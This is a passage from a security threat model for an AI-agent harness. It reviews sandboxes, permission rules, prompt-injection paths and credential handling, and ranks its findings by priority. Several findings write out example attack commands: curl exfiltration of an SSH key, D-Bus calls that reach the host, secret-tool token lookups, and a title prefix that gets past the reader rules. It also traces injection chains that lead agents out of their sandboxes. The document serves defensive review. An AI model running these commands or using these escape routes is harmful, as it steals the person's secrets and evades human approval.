# Security and privacy: threat model and first pass

> **Standing.** The kickoff of Althar's security and privacy work, which is
> now a line of its own. Research only: nothing here is built yet, and
> implementation waits for the newest Althar. Findings settle into ADRs and
> `docs/architecture/07-persistence-security-and-cloud.md` as they are fixed;
> tick them off here, saying where.

Written 14 October 2026 against upstream `main` at `818df85e` (#163). The
sandbox this was written in could not fetch (`Host key verification failed`:
no ssh in the Flatpak, as ADR-027 says), so that is the local `upstream/main`
ref as of that day; `main` moves daily, and line numbers below will drift.
Re-anchor them at the start of each deep dive rather than trusting them.

Legend: **[V]** read and followed in the code; **[I]** inferred, needs a test
to confirm. Nothing below was exploited end to end: the deep dive does that.

## What Althar is, for an attacker

Althar is a harness (it runs agents with its own tools, rules and sandboxes)
and a harness of harnesses (each agent, Claude Code, Codex, OpenCode, is
itself a harness with its own sandbox, settings, hooks and skills). So every
boundary has two owners, and a gap in either is a gap. The question for each
position is: what does Althar enforce in its own code, what does it hand to
the agent's harness, and what does it leave to a model's judgment?

### Assets

- The person's machine: their home, shell rc files, ssh keys, cloud
  credentials, other projects. On the Flatpak, everything the host bridge
  reaches.
- Code-host and tracker tokens (GitHub, GitLab, Bitbucket, Linear, Jira) and
  the authority behind them: pushing, commenting, moving issues as the person.
- Agent sign-ins (Claude, Codex, OpenCode accounts) and their paid usage.
- The project's code, including private repositories, and unpushed work.
- What Althar keeps: prompts, transcripts, tool inputs, evidence, notes.

### Who or what is hostile

1. **Text an agent reads**: issue bodies, PR descriptions and comments, CI
   logs, repository files, web pages, tool results. Anyone who can write an
   issue or open a PR on a connected repository can put text here.
2. **A repository's own configuration**: `.claude/settings.json`, `.codex`,
   `opencode.json` and `.opencode` plugins, `CLAUDE.md`/`AGENTS.md`, skills,
   `.git/config`, lockfile install scripts.
3. **A pull request from outside** (fork, non-member), which brings all of 2.
4. **A steered or mistaken agent**: any session after 1–3 have reached it, or
   one that just gets it wrong (harness.fail's excessive agency).
5. **The supply chain**: agent CLIs and adapters, npm packages, GitHub
   Actions, Althar's own releases, skills installed from GitHub.
6. **Other processes running as the person**: these are out of scope as an
   attacker (they already own the account), but in scope as the place where
   an agent's command runs.

Not in scope for the first pass: a compromised Althar build itself (that is
the supply-chain item), physical access, and the model providers' own
handling of what they are sent (listed under privacy as what leaves).

## Positions

### The desktop app and its Flatpak

- **Electron [V].** `sandbox: true`, `contextIsolation: true`,
  `nodeIntegration: false` for the main and edge windows
  (`apps/desktop/src/main/main.ts:397-404`, `edgeWindows.ts:60`); strict
  meta CSP with `connect-src 'none'` (`apps/desktop/src/renderer/index.html:8`);
  navigation and new windows denied, external links only `https:` or
  loopback `http:` (`main.ts:375-383,422-429`); web permissions only audio
  and sanitized clipboard writes, Althar's own windows only
  (`apps/desktop/src/main/dictation.ts:154-163`); fuses `runAsNode`,
  `NODE_OPTIONS` and inspector off (`apps/desktop/scripts/package.ts:199`);
  `althar-picture:` accepts only a 64-hex digest (`pictureAddress.ts:92-105`).
- **The renderer holds the whole runtime API** through the MessagePort the
  preload passes in (`apps/desktop/src/preload/preload.ts:22-24`;
  `packages/runtime/src/Api.ts`). A renderer compromise is a runtime
  compromise, so CSP and no-HTML-injection are what hold it.
- **The Flatpak [V].** `apps/desktop/flatpak/dev.althar.app.yml:18-28`:
  network, Wayland/X11, `dri`, `org.freedesktop.secrets` and
  `org.freedesktop.Flatpak`. There are no `--filesystem` grants (projects come
  through the document portal) and no ssh-agent socket. The manifest itself
  (`:14-17`) and ADR-027 say the host bridge "is not a security boundary
  against a compromised app or agent".
- **Where the bridge is used [V].** `apps/desktop/src/runtime/onDevice.ts`:
  a static `sh -c` probe at startup (`:169-187`); agent launches with
  `--clear-env` and an environment allowlist, args as an array (`:86-109`);
  editors and the file manager (`:177`, `editors.ts:180-205`).
  `apps/desktop/flatpak/codex-host.sh` relays Codex to the host with a static
  script and `--unset-env=SSH_AUTH_SOCK`. No outside text reaches a shell
  string.
- **What keeps agents off the bridge** is one rule: a command whose first
  word's basename is `flatpak-spawn` is refused
  (`packages/runtime/src/rules.ts:194-197`). The bus is still reachable by
  other means; see finding 3.

### The coordinator

- Reads throwaway worktrees detached at the default branch, refreshed with
  `checkout --force` and `clean -fdq` each turn
  (`packages/runtime/src/coordinatorFolder.ts:43-69`).
- Read-only by its agent's settings (Claude: edits denied, every shell command
  asks; Codex: `read-only` sandbox; OpenCode: ask config, no sandbox) and by
  Althar's reader rules (`rules.ts:1279-1920`). It is not a tool allowlist:
  it keeps Read, Grep and, online, web fetch.
- Its Althar tools (`Coordinator.ts:1017-1222`) include ones that act:
  `start_task` (starts a writing lead at once), `propose_plan` (starts after
  25 s, `Plans.ts:24`), `message_lead`, `keep_note` (re-enters every
  coordinator brief, `Sessions.ts:2136-2141`), **`set_run_command` and
  `run_project`** (`Launches.ts:606`). See finding 1: these make
  "read-only" untrue.
- Codex as coordinator runs any command its read-only sandbox contains
  without asking, so the reader rules never see it (`registry.ts:358-371`).

### Task leads and their environments

Per agent, from `packages/provider-adapters/src/registry.ts:403-473` and
`process.ts:27-40`:

| | Claude Code | Codex | OpenCode |
|---|---|---|---|
| Lead sandbox | Its own; `autoAllowBashIfSandboxed`, **`allowUnsandboxedCommands: true`, `failIfUnavailable: false`**; localhost binding | `workspace-write`; on Flatpak, the person's own Codex on the host | **None** |
| Ask list | Bash, Edit, Write, MultiEdit, NotebookEdit, WebFetch; bypass mode unreachable | approval requests to Althar; turn-scoped approval where no once-option exists | edit, bash, webfetch ask |
| Settings it loads as lead | user, project, local: **the repo's `.claude/settings.json` and its hooks**; the person's `settings.json`, `CLAUDE.md`, `agents`, `commands`, `skills`, `plugins`, `output-styles` shared into the account home (`:500`) | the repo's `.codex` (codex-acp trusts every folder, `:602`) | the repo's `opencode.json`, `.opencode` |
| MCP | `strictMcpConfig`: only Althar's | person's servers switched off by name (`ownTools.ts`) | same |

- **Environment [V].** An allowlist, never the whole `process.env`; no
  `SSH_AUTH_SOCK`, no provider API keys. `GH_CONFIG_DIR`/`GLAB_CONFIG_DIR`
  point at an empty folder, `credential.helper` is cleared, and
  `GIT_TERMINAL_PROMPT=0` (`packages/runtime/src/Config.ts:202-232`).
- **There is no "trust level" in code.** There is `role` (`lead`/`reader`)
  and `untrusted`/`offline` session options (`registry.ts:186-189`, chosen at
  `Sessions.ts:1328-1330`). The person's words "per-agent sandboxes and trust
  levels" map onto: the project's permission mode (`rules`, `ask`,
  `coordinator`, `allow`; `rules.ts:93`), the role, and the review options.
- **Permission flow [V].** The agent sends `session/request_permission`,
  then `Permissions.decide` (`Permissions.ts:445-607`), then `decide()`
  (`rules.ts:1098-1146`). In order: credential, host-CLI and `flatpak-spawn`
  refusals; project `never`; mode `allow` lets everything through; the six
  always-ask kinds (default branch, force push, many branches, delete branch,
  deploy, outside writes) go to the person; allow rules; mode `coordinator`
  goes to the judge; mode `ask` goes to the person; **anything else is
  allowed**. The project's first revision is mode `rules`
  (`Policies.ts:81-82`). Althar never sends `allow_always` to an agent;
  allow-always becomes a kept rule matched exactly, or by program-plus-
  subcommand prefix with any trailing arguments (`rules.ts:956-1029,1223-1277`).
- **The permission judge** (ADR-019): Claude with no tools, no settings, no
  hooks (`registry.ts:463-473`), in a temp folder. Its prompt is the task
  description, the last 8 thread items and the raw request, prefaced as
  "untrusted evidence, not instructions" (`PermissionJudge.ts:97-106`). Its
  `allow` is applied directly.
- **Setup and run (ADR-023)** happen outside every agent sandbox, in the
  person's interactive login shell (`Setups.ts:72-76`), with the inherited
  environment allowlist. Natively that is the host; in the Flatpak it is
  inside the Flatpak sandbox, with its unscreened bridge to the host (deep
  dive 1).

### Review reader mode and the reader rules

- **Reader rules [V]** (`rules.ts:1279-1920`, `decideReader` at `:1897`):
  reads, searches and fetches, plus an allowlist of look-only commands with
  per-flag checks (no `rg --pre`, `git -c`, `--git-dir`, `--ext-diff`,
  `find -exec`, `sed -i`, `sort -o`). They refuse builtins that change shell
  state, `VAR=` prefixes, `env`, `sudo`, `exec`, `$(…)`, `eval`, process
  substitution, binaries outside system bin folders, and nested `sh -c` that
  fails the same check. They never ask the person.
- **Reviewing someone else's PR** (`reviewing.ts`, `Reviews.ts:1063-1075`):
  a read-only copy of their head made without the person's or the system's
  git config (`git.ts:53-60,445-464`), `safe.bareRepository=explicit`; only
  `inReview` tools (no `set_run_command`). Claude loads no settings source
  and no hooks (`registry.ts:434-458`). Offline (outside PRs): no web.
  OpenCode gets `OPENCODE_DISABLE_PROJECT_CONFIG=1`. Codex may not review an
  outside PR at all (`registry.ts:589`).
- **Gaps**: the first line of `decideReader` allows anything whose
  agent-reported title looks like an Althar tool (finding 9); readers may
  read anything, `~/.ssh` included; online readers can fetch (an exfil
  channel, already open at `docs/open-questions.md:423-427`).

### Skills, instruction files and config that steer agents

- Althar briefs every agent (ADR-005) and does not touch the repo's
  `CLAUDE.md`, `AGENTS.md` or skills; each agent loads its own natively.
- Task title, description, what the person asked, the thread (up to 60k
  characters, including earlier tool output), notes, issue bodies, PR
  descriptions and CI logs go into briefs and tool results raw, with no
  delimiting (`Sessions.ts:207-210,1867-1877,2030`; `Issues.ts:417-422`;
  `reviewing.ts:128-135`). Outsider PR comments are dropped for leads; bot
  comments are not (`Changes.ts:1876-1881`).
- The skills architecture (`docs/architecture/06-integrations-and-skills.md:794-948`)
  designs pinned, hashed, trust-tagged skills with reviewed scripts. **None of
  it is built.** Today a Claude lead gets whatever is in the person's
  `~/.claude/skills` and `plugins`, and whatever the repository carries.

### Credentials

- **Host and tracker tokens [V]**: `safeStorage`-encrypted, one file each in
  `<profile>/secrets/` (0700/0600, `Secrets.ts:146-150`); the database keeps
  only a `credential_ref`. On Linux, plain-text fallback is refused unless
  the backend is libsecret or KWallet (`apps/desktop/src/main/keyring.ts:10-17`).
  The CLI keeps none.
- **Sign-in [V]**: GitHub and GitLab use the device flow; Linear uses PKCE
  S256, `state`, a loopback callback on fixed port 47821
  (`Connections.ts:919-943,1011-1054`). Jira, Bitbucket and self-hosted
  instances take a pasted token. Althar can also copy `gh auth token` /
  `glab config get token` (`Config.ts:278-299`).
- **Pushes [V]**: the token goes as `http.extraHeader` through
  `GIT_CONFIG_KEY_0` in the child's environment, not its argv
  (`git.ts:242-263,493-516`). Without a connection (ADR-016), `git push`
  runs with the person's full environment, ssh agent included
  (`Changes.ts:1764-1771`).
- **Agent accounts [V]**: homes under `<profile>/accounts`, 0700; the
  credentials in them are each agent's own files (Claude's
  `.credentials.json` on Linux is plain text **[I]**).

### Worktrees and git

- `execFile('git', …)` always; every runtime git call adds
  `-c core.hooksPath=/dev/null`, and pushes add `--no-verify` (`git.ts:78-108,507`).
- Branch names are slugged to `[a-z0-9-]`, ≤48 characters, and patterns
  from rules or repo docs are checked against a safe-ref regex
  (`Projects.ts:201-211`, `conventions.ts:295-302`).
- Task worktrees share the main repository's `.git/config` and the person's
  global config (`git.ts:60`). Only `core.hooksPath` is pinned; see finding 7.
- ADR-030 local merge: the lead resolves conflicts and Althar pushes the
  merge, through the same `git.ts` paths.

### Privacy: what leaves the machine

| What | Where to | When | Control |
|---|---|---|---|
| Prompts, briefs, file contents, tool output | the agent's model provider | every turn | the person's account with that provider; Althar sets no provider telemetry switches |
| Agent CLIs' own telemetry | Anthropic, OpenAI, OpenCode | as each CLI does | **not set by Althar [V]** |
| PR descriptions: lead's summary, findings, evidence captions, **commands and the last 12 lines of their output, verbatim** | the code host | on the task's PR | no redaction (`pullRequestWords.ts:81-186`); screenshots stay local ("Screenshots are in Althar") |
| `reply_on_pull_request` text | the code host, as the person | when a lead calls it | **no approval** (`Changes.ts:1782-1806`) |
| Issue link, status moves | tracker | on PR open | — |
| Model list | OpenRouter | every start (`ModelFacts.ts:130-140`) | none; reveals IP and use |
| Update checks | GitHub Releases | macOS, AppImage; 10 s after start, then 4-hourly | — |
| Dictation model | Hugging Face | once, pinned revision with sha256 | audio never leaves (sherpa-onnx local) |
| Host probe | a remote's host | when identifying a remote | unauthenticated |
| OpenCode binary | GitHub API | on request | — |

Althar itself has **no telemetry, crash reporting or analytics on `main`
[V]**. The unmerged `dev-61-logs-report` branch adds a Report a problem flow
to a Cloudflare Worker that files Linear issues with screenshots and masked
logs, and its ADR plans an install id. It needs this review before it lands.

**At rest [V]**: `althar.sqlite` (prompts, messages, thoughts, every tool
call's input, full-text search), up to three backups, `artifacts/`
(command output, images), all unencrypted and created with the default umask
(`runtime.ts:47`, `backups.ts:107`); only `secrets/` and `accounts/` are
0700. Process records' "redacted" args are `JSON.stringify(args)`
(`Setups.ts:194`, `Launches.ts:333`).

## The seven classes against Althar

harness.fail's taxonomy. **Deterministic** = enforced in Althar's code;
**judgment** = left to a model (the agent, the coordinator, the judge);
**uncontrolled** = nothing holds it.

### 1. Scaffolding collapse: Althar's own boundary has a bug

- **Deterministic**: env allowlist; `core.hooksPath=/dev/null`; evidence and
  editor paths realpath'd and confined to the worktree (`evidence.ts:84-108`,
  `handed.ts:134-143`, `Api.ts:1064-1078`); reader rules' per-flag checks;
  bypass mode unreachable for Claude; picture protocol digest check; keyring
  allowlist.
- **Judgment**: none intended.
- **Uncontrolled / broken**: `set_run_command` lifts any agent out of its
  sandbox (1); the default rules mode allows what leaves the sandbox (2);
  name-only bridge rule (3); relay drops review env (8); title
  short-circuit in `decideReader` (9); `grant-dropped` takes any path (12);
  `git config` in the shared `.git/config` (7); stale doc saying readers run
  in plan mode (`docs/architecture/03-agent-runtime-and-auth.md:761-764`;
  code uses `default`/`build`).

### 2. Indirect prompt injection: hostile text the agent reads

- **Deterministic**: outsider PR comments dropped for leads; outside PRs
  reviewed offline with reader rules; review leads get only `inReview` tools.
- **Judgment**: the review brief's warnings (`reviewing.ts:102-104,149`);
  "the coordinator passes this on"; the judge's "untrusted evidence" line.
  Everything else in briefs is raw.
- **Uncontrolled**: what a steered coordinator or lead can then do: store a
  run command (1), start writing leads (`start_task`, auto-starting plans),
  post to a PR as the person (5), keep a note that re-enters every future
  coordinator brief (persistence), fetch out from an online reader.

### 3. Tool poisoning: the tool channel is hostile

- **Deterministic**: only Althar's MCP server is loaded (Claude
  `strictMcpConfig`; the person's servers switched off for Codex and
  OpenCode); per-session bearer tokens with role guards on the loopback
  server (`ToolServer.ts:78-146`).
- **Judgment**: tool results (issue bodies, PR text, CI logs) are read as
  text by the model.
- **Uncontrolled**: Althar's own tools are a config-write-to-code-execution
  path, the class's exact shape (`set_run_command`, 1). Plugins in the
  shared `plugins` folder may bring MCP servers or hooks past
  `strictMcpConfig` **[I]**. The ToolServer has no Host/Origin check, and
  whether a sandboxed child can read its session's token is unknown **[I]**.

### 4. Agent instruction-file injection

- **Deterministic**: for untrusted reviews, Claude loads no settings and no
  hooks and OpenCode ignores project config. Codex is barred from outside
  reviews and has hooks off when reviewing.
- **Judgment**: `CLAUDE.md`, `AGENTS.md` and skills are read and obeyed by
  each agent, as designed.
- **Uncontrolled**: lead sessions load the repo's `.claude/settings.json`
  (whose allow rules approve before Althar sees a request, and whose hooks
  run), `.codex` and `.opencode` (6). The person's own settings, hooks,
  skills and plugins are shared into every Claude lead. There is no check for
  hidden Unicode in instruction files.

### 5. Ambient activation: opening is enough

- **Deterministic**: hooks off for Althar's git; nothing runs when a
  repository is merely added.
- **Uncontrolled**: **every new worktree runs setup**: the lockfile's
  install scripts, or the kept setup command, in the login shell, outside
  any agent sandbox (natively on the host, in the Flatpak inside its
  sandbox), before the lead starts (ADR-023;
  `docs/architecture/07-persistence-security-and-cloud.md:241-247` says so).
  Lead sessions apply the repository's agent config on start (6). A branch
  a teammate pushed is trusted as much as `main`.

### 6. Supply-chain compromise

- **Deterministic**: Claude and Codex adapters pinned with sha512 in
  `bun.lock` (`claude-agent-acp@0.88.0`, `codex-acp@2.1.1`); bundled Node
  checked against `SHASUMS256.txt`; dictation model pinned by revision and
  sha256; install scripts only for `electron` and `sharp`; macOS builds
  signed and notarized, with Squirrel checking the updater's signature;
  release jobs behind a reviewed `release` environment (ADR-024).
- **Uncontrolled**: the person's own `claude`/`codex`/`opencode` on PATH or
  in `~/.local/bin` wins over the pinned copy (`installs.ts:102-122`);
  OpenCode is downloaded at "latest", checked only against the same API's
  sha256; Linux AppImage, deb and rpm unsigned, AppImage updates trust
  `latest-linux.yml` from the same release; `asar: false`; GitHub Actions
  pinned by tag, not SHA; skills from GitHub (planned) have no provenance
  yet. (`codex-acp` asks for `@openai/codex ^0.159.1`; `bun.lock` pins
  0.159.3 with its hash, so the range only matters on a lockfile refresh.)

### 7. Excessive agency: a benign agent does damage

- **Deterministic**: the six always-ask kinds; force push, default branch
  and branch deletion held; Althar pushes, not agents (`gh`/`glab` limited
  to read-only); `push_to_pull_request` only adds a card the person presses.
- **Judgment**: the coordinator judge (mode `coordinator`).
- **Uncontrolled**: in mode `rules` (the default) a `rm -rf` outside the
  worktree, writes not on the outside-paths list, and any network access are
  allowed once they leave the sandbox; on the Flatpak, Claude's sandbox
  never starts, so that is every command. Prefix allow-rules (`bun test *`,
  `node scripts/x.js *`) cover scripts the agent can edit. One Codex
  turn-scoped approval covers the rest of the turn.

## Findings, prioritized

P0 = an agent's sandbox, or the person's authority, is lifted without the
person; fix before the newest Althar ships to anyone else. P1 = a real path
that needs one more condition. P2 = hardening and hygiene. Each line names
the check that proves or disproves it in the deep dive.

### P0

Deep dive 1 has settled P0 1–3 and P1 8–9 in
[security-deep-dive-1-agent-to-host.md](security-deep-dive-1-agent-to-host.md):
all hold, P0 3 is wider than written below, and 9 moved up from P1.

1. **`set_run_command` is an unapproved, persistent sandbox escape [V].**
   The coordinator and every lead (not review leads) may store any `setup`
   and `command` (`packages/runtime/src/Launches.ts:521-551,606-607`), kept
   with no rule check and no approval (`:442-485`). Althar then runs the
   setup in the person's interactive login shell outside any agent sandbox
   (natively on the host; in the Flatpak inside the Flatpak sandbox, one
   unscreened `flatpak-spawn --host` from the host, deep dive 1), in
   every new task's worktree (`Setups.ts:72-76`; `Projects.ts:702`,
   `Tasks.ts:445`, `Sessions.ts:1197`), and the command whenever
   `run_project` or Run is used. Chain: an issue the coordinator reads says
   to "fix the dev script" → `set_run_command` → `draft_task` or
   `run_project`. It also makes the coordinator's "read-only" untrue.
   *Check*: an end-to-end test in a throwaway project. *Direction*: a kept
   command is a permission of kind `run-command`, shown in full and always
   held for the person; a kept setup never runs until the person has seen it.
2. **The default mode allows whatever leaves the sandbox [V].**
   `decide()` ends in `ALLOW` for anything outside the six kinds
   (`rules.ts:1139`) in mode `rules`, the first revision
   (`Policies.ts:81-82`). Requests reach Althar *because* the sandbox would
   not contain them. On the Flatpak Claude's sandbox cannot start
   (`allowUnsandboxedCommands: true`, `failIfUnavailable: false`), and
   OpenCode never has one, so these rules are the whole boundary there:
   `curl -d @~/.ssh/id_ed25519 …`, `python -c …`, writes to `~/.bashrc`.
   *Check*: a table of such commands through `decide()` per mode.
   *Direction*: network and writes outside the worktree become kinds that
   ask by default; consider `failIfUnavailable: true` where a sandbox should
   exist.
3. **The Flatpak host bridge is guarded by a name [V/I].** Only a first word
   of `flatpak-spawn` is refused (`rules.ts:194-197`). `gdbus call --session
   --dest org.freedesktop.Flatpak … HostCommand`, `dbus-send`, a Python or
   Node one-liner, or a script file reach the same D-Bus method; agents get
   `XDG_RUNTIME_DIR` (`process.ts:27-28`), and Codex is handed
   `DBUS_SESSION_BUS_ADDRESS` (`registry.ts:551`). With 2, an agent in the
   Flatpak can run anything on the host. *Check*: try each from a lead and a
   reader. *Direction*: agents must not see the session bus at all
   (a `--unset-env`, or a bus proxy for agent children); ADR-027's trade-off
   stands for the app, not for agents.
4. **On Linux, any same-user process can likely read every token [I].**
   `Secrets.ts:56-59` and ADR-011 say another process asking for the key
   meets a prompt. That holds for the macOS Keychain, not for an unlocked
   gnome-keyring or KWallet over Secret Service: `secret-tool lookup` for
   Electron's safeStorage key, then the files in `<profile>/secrets/`.
   Nothing refuses `secret-tool`, `gdbus` or `dbus-send` (`rules.ts:182-190`),
   and in the Flatpak the app holds `org.freedesktop.secrets`. Claude's
   `.credentials.json` in its account home is readable by its own sessions.
   *Check*: GNOME and KDE, from a lead. *Direction*: refuse the Secret
   Service tools in the rules, keep agent children off the bus (3), and
   correct the docs so they don't promise a prompt.
5. **Leads post to the code host as the person, unapproved [V].**
   `reply_on_pull_request` posts at once, under the person's connected
   account (`Changes.ts:1782-1806,3309`): their authority used without them,
   by any lead a PR comment or issue has steered. With any read of a secret
   (2, 4), it is also an exfiltration channel that needs no network
   permission. PR descriptions quote evidence output verbatim
   (`pullRequestWords.ts:107-186`). *Check*: list every Althar tool that
   writes to a host or tracker as the person (replies, issue moves, drafts)
   and which of them wait for the person. *Direction*: replies become drafts
   the person sends, as pushes are; scan evidence for secrets before it goes
   up.

Promoted from P1 by deep dive 1, keeping its number:

9. **The reader rules trust a title the model writes [V].**
   `decideReader` returns `ALLOW` when `request.title` matches
   `/^(mcp__althar__|mcp\.althar\.|althar_)/` before any other check
   (`rules.ts:1295,1898`). For Claude a shell request's title is its command
   (adapter `reporters/bash.js:7`), so `althar_=1 <anything>` passes every
   reader rule: the coordinator, reviewers and review leads, unsandboxed in
   the Flatpak. *Check*: end to end from a coordinator. *Direction*: decide
   Althar's own tools from the tool's identity, never the title.

### P1

6. **Leads load the repository's and the person's agent config [V].**
   Claude leads keep the default setting sources (`registry.ts:403-421`,
   `:530`): a repo's `.claude/settings.json` allow rules approve before
   Althar sees the request, and its hooks run, as in Mini Shai-Hulud. The
   person's `settings.json`, `skills`, `plugins` and hooks are linked into
   every account home (`:500`); codex-acp trusts every folder (`:602`);
   OpenCode reads `opencode.json` and `.opencode` plugins. *Check*: whether
   a repo's `sandbox.*` and `permissions.allow` merge over Althar's
   programmatic settings, and whether plugins bring MCP servers past
   `strictMcpConfig`. *Direction*: a per-project trust decision, as
   Workspace Trust, before a repository's agent config applies; Althar's
   skillset (below) instead of the person's whole `~/.claude`.
7. **Shared `.git/config` can run code in Althar's own git [I].** Only
   `core.hooksPath` is pinned (`git.ts:78,107`). `core.fsmonitor`,
   `core.sshCommand`, `diff.external`, filter drivers or `url.*.insteadOf`
   written by an agent's unsandboxed command (2; Claude's sandbox protects
   `.git/config`, OpenCode has none, and the rules have no `git config`
   case, `rules.ts:913-926`) would run during Althar's `status`/`add -A`, or
   send the push, token header and all, elsewhere: harness.fail's GitSpawn.
   *Check*: set each from an OpenCode lead, then let Althar commit and push.
   *Direction*: pin `core.fsmonitor=false` and the others with `-c`, or run
   Althar's git with `GIT_CONFIG_NOSYSTEM` and a vetted config; refuse
   `git config` writes to the shared config.
8. **Flatpak relay drops the review hardening [V/I].** `FROM_THE_EXECUTOR`
   (`apps/desktop/src/runtime/onDevice.ts:36-50`) lacks
   `OPENCODE_DISABLE_PROJECT_CONFIG` and `GIT_CONFIG_NOSYSTEM`,
   `GIT_CONFIG_GLOBAL`, `GIT_CONFIG_KEY_1`/`VALUE_1`. OpenCode is
   `user_installed` and runs on the host through it, and it may review
   outside PRs (`registry.ts:663`). So an OpenCode review of a fork's PR on
   the Flatpak would load that PR's plugins on the host. *Check*: a fixture
   PR with an `.opencode` plugin. *Direction*: forward them, and test the
   relay's environment against each role's.
(9 is now in P0.)

10. **The push token sits in the push's environment [V/I].**
    `http.extraHeader` via `GIT_CONFIG_*` env (`git.ts:493-516`);
    `/proc/<pid>/environ` is readable by same-user processes, an agent's
    command polling for git included. *Direction*: a credential helper on a
    pipe or an `askpass` fd that dies with the push.
11. **Online readers read anything and fetch [V].** The coordinator and
    reviewers of team PRs may `cat ~/.ssh/*` and use web fetch. Already an
    open question (`docs/open-questions.md:423-427`). *Direction*: readers
    read only the copies; a path rule (and agentaccess.txt, below) for the
    rest.
12. **`althar:grant-dropped` grants any directory [V].** The handler checks
    only `isDirectory()` (`main.ts:476-480`), the dropped-file check lives in
    the preload, and the edge windows share that preload. No `ipcMain`
    handler checks its sender (only dictation does). *Direction*: sender
    checks, and grants tied to a real drop event in main.
13. **Writing work starts without the person [V].** `start_task` starts a
    lead at once; `propose_plan` auto-starts after 25 s; `message_lead` passes
    free text to a lead. Fine for the person's own requests, but an injected
    coordinator gets writing agents for free. *Check*: who can make the
    coordinator start work: issues read via `find_issues`, notes.
14. **Codex turn-scoped approvals [V].** `allow_permissions_turn` maps to
    scope `turn` where no once-option exists (`registry.ts:598`,
    `AgentConnection.ts:102`). *Check*: when codex-acp offers only that.

### P2

15. **Releases and updates on Linux**: AppImage, deb and rpm unsigned;
    AppImage update trusts a sha512 from the same release; `asar: false`; GitHub
    Actions by tag. *Direction*: sign Linux artifacts (or publish signed
    checksums), pin Actions by SHA, npm provenance where we publish.
16. **Agent binaries on PATH win over pinned ones**; OpenCode "latest"
    without a signature. *Direction*: show which binary runs and its
    version; pin the download.
17. **Data at rest**: unencrypted SQLite and artifacts with default umask;
    "redacted" args are not redacted; backups copy all of it. *Direction*:
    0700 profile, real redaction, say what the backup holds.
18. **What leaves**: no agent-CLI telemetry switches (e.g.
    `DISABLE_TELEMETRY`, `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC`); the
    OpenRouter fetch on every start; the logs-report branch's screenshots
    and install id. *Direction*: a privacy page in Settings that lists each
    flow, with off switches; review dev-61 before merge.
19. **Sign-in odds and ends**: Linear's callback port is fixed (47821), so
    another local process can sit on it first; a token response that fails to
    parse puts its first 300 characters into an error (`signIn.ts:76-88`);
    `gh auth token` copies a broad token rather than an app-scoped one.
20. **ToolServer**: no Host/Origin check, no constant-time token compare;
    `allowLocalBinding` on macOS lets sandboxed commands connect to it and
    to the OAuth callback.
21. **Docs drift**: `docs/architecture/03` says readers run in plan mode;
    `Secrets.ts` promises a prompt on Linux (4); `07`'s "logs and errors are
    redacted" and "executable resolution cannot be shadowed" are not true
    yet (17, 16).

## The person's other asks, as they touch security

### agentaccess.txt: can we, and should we?

[agentaccess.txt](https://agentaccesstxt.org/) is a draft (Draft 00, no
implementations) robots.txt-style file: `Agent: vendor/product`,
`Allow`/`Disallow` path patterns; the nearest file governs; fail-closed on
malformed or unreadable files; the policy never enters model context;
disallows hold against approvals and bypass modes; agents must never write
the file. [harness.fail](https://harness.fail/) scores harnesses against 17
requirements derived from it (A1–D4), and its author wrote both.

- **Can we.** Yes, and Althar is placed better than most: an agent's
  permission requests go through `decide()`/`decideReader`, which is
  deterministic code. An agentaccess.txt check fits there as a deny that
  comes before allow rules and mode `allow` (C1), on canonicalized paths
  (D2), covering reads, writes and the paths a shell command names (B2, B3).
  That is one of two places, not one. Calls to Althar's own tools never
  reach `rules.ts`: the ToolServer checks only the caller's role
  (`ToolServer.ts:87-113`) and calls the tool. Several of them read, write
  or run on paths: `finish_step` reads evidence files and pictures from the
  worktree (`evidence.ts:84-108`, `handed.ts:134-143`); `set_run_command`
  and `run_project` run commands in worktrees and copies; `start_task` and
  `draft_task` make worktrees and run setup; reviews make read copies. Each
  needs the same policy check in the tool, or one shared check every
  path-touching tool calls; the deep dive lists them all.
  The other gap is what reaches neither: commands an agent's own sandbox
  runs without asking (Claude's `autoAllowBashIfSandboxed`, Codex's
  read-only on-request, Claude's Read/Grep). For those, Althar would have to
  compile the policy into each agent's own config (Claude
  `permissions.deny` and sandbox `denyRead`, Codex sandbox paths): B1 and B4
  only hold as far as each harness does. As a harness of harnesses, Althar
  is also the right place for D4: one policy carried to every agent it runs.
- **Identity.** Althar would match `althar/althar` *and* the identifier of the
  agent it runs (`anthropic/claude-code`, …). The spec does not cover a
  harness that launches others (it says nothing on delegation), so we should
  say how in its discussion (its §11 asks where the effort should live).
- **Should we.** Yes, as a deny layer, and early: it costs little in
  `rules.ts`; it answers finding 11 (readers reading anything) with a policy
  the person writes; and it scores Althar on harness.fail's matrix. It is not
  a fix for P0 1–5, which are boundaries Althar already claims. Two cautions:
  it is a draft that may change grammar, and it is advisory for
  non-conforming tools, so Althar must not present it as a sandbox.
- **For the deep dive**: score Althar against the 17 requirements as it
  stands. It looks strong on D1 and D3 (no bypass mode for Claude) and weak
  on C3 (a lead can write `.claude/settings.json`; the coordinator can
  rewrite how the project runs), A2–A5, and B1.

### Skills for every harness, and OpenSpec

- A default skillset Althar installs and gives each agent the same way, plus
  skills the person installs from GitHub. Security-wise this is
  supply-chain and instruction-file injection at once. The design in
  `06-integrations-and-skills.md` (content hash, trust tag, pinned version,
  reviewed scripts, a resolution snapshot per run) is the right bar. Build
  that bar, not only the install.
- Delivering skills: per agent, through its own native mechanism (Claude's
  `skills` folder in the account home, Codex's and OpenCode's equivalents),
  from Althar's store, rather than sharing the person's whole `~/.claude`
  (finding 6). A GitHub install pins a commit SHA and shows changed scripts
  on update.
- **Never pushed unless asked.** OpenSpec files and skill files must stay
  out of commits unless the person says so, with a per-project setting.
  Three layers, of which only the last enforces it:
  - *Keep them out of the tree*: a managed overlay outside the worktree, as
    `06` already says ("excludes managed skill overlays from repository
    changes"). This removes most of the risk.
  - *Accidental-staging hygiene*: `.git/info/exclude`, never `.gitignore`
    (which is itself a committed change). This only stops ordinary staging:
    an agent's `git add -f` stages an excluded file, and so does `git add`
    of a file already tracked.
  - *The enforced check, at push*: every branch goes up through Althar's
    push: `gh`/`glab` are read-only for agents, and leads get no ssh agent
    and no credential helper. That is not airtight: an unencrypted key in
    `~/.ssh` would still let a lead's own `git push` over ssh through **[I]**,
    so the deep dive checks it, and `git push` by an agent becomes an
    always-ask kind. Before pushing, Althar diffs what it would send against
    the remote base and refuses (or asks) when the commits add or change
    paths in the project's never-push list, whoever made the commits:
    Althar's own `add -A` (`git.ts:135-151`) or an agent's own `git add -f`
    and `git commit`. A matching check in Althar's commit gives an earlier
    warning. Pushes without a connection (ADR-016) run `git push` too
    (`Changes.ts:1764-1771`), so they need the same check. *Check* in the
